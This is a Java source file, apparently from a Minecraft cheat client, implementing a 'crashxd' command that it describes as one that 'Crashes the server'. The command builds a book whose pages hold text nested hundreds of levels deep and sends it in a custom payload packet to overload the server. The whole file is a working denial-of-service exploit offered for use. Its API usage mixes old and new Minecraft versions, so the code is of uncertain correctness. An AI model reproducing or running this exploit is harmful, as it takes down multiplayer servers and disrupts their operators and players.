package net.augustus.commands.impl;

import io.netty.buffer.Unpooled;
import net.augustus.commands.Command;
import net.minecraft.item.ItemStack;
import net.minecraft.item.Items;
import net.minecraft.nbt.NbtCompound;
import net.minecraft.nbt.NbtList;
import net.minecraft.nbt.NbtString;
import net.minecraft.network.PacketByteBuf;
import net.minecraft.network.packet.c2s.play.CustomPayloadC2SPacket;
import org.apache.commons.lang3.RandomStringUtils;

public class CrashCommand extends Command {
   public CrashCommand() {
      super("crashxd");
   }

   @Override
   public void commandAction(String[] args, String rawMessage) {
      int n = 850;
      if (args.length > 1) {
         try {
            n = Integer.parseInt(args[1]);
         } catch (Exception e) {
            this.sendChat("§7" + this.getCommand() + " [§2Strength (default 850)§7]");
            return;
         }
      }

      StringBuilder sb = new StringBuilder();
      sb.append("{");

      for (int i = 0; i < n; i++) {
         sb.append("extra:[{");
      }

      for (int j = 0; j < n; j++) {
         sb.append("text:a}],");
      }

      sb.append("text:a}");
      ItemStack stack = new ItemStack(Items.WRITABLE_BOOK);
      NbtCompound tag = new NbtCompound();
      NbtList tagList = new NbtList();

      for (int k = 0; k < 2; k++) {
         tagList.addElement(new NbtString(sb.toString()));
      }

      tag.putString("author", RandomStringUtils.random(20));
      tag.putString("title", RandomStringUtils.random(20));
      tag.putByte("resolved", (byte)1);
      tag.put("pages", tagList);
      stack.setNbt(tag);
      PacketByteBuf buf = new PacketByteBuf(Unpooled.buffer());
      buf.writeItem(stack);
      String str3;
      if (Math.random() > 0.5) {
         str3 = "MC|BEdit";
      } else {
         short s = 21851;
         str3 = "MC|BSign";
      }

      String str4 = str3;
      mc.getNetworkHandler().sendPacket(new CustomPayloadC2SPacket(str4, buf));
      this.sendChat("XDDDDDDDDDDDDDDDDDDDDDDDDDDDDDDDDDDDDDDDDDD");
   }

   @Override
   public void helpMessage() {
      this.sendChat("§c" + this.getCommand() + "§7 (Crashes the server)");
   }
}
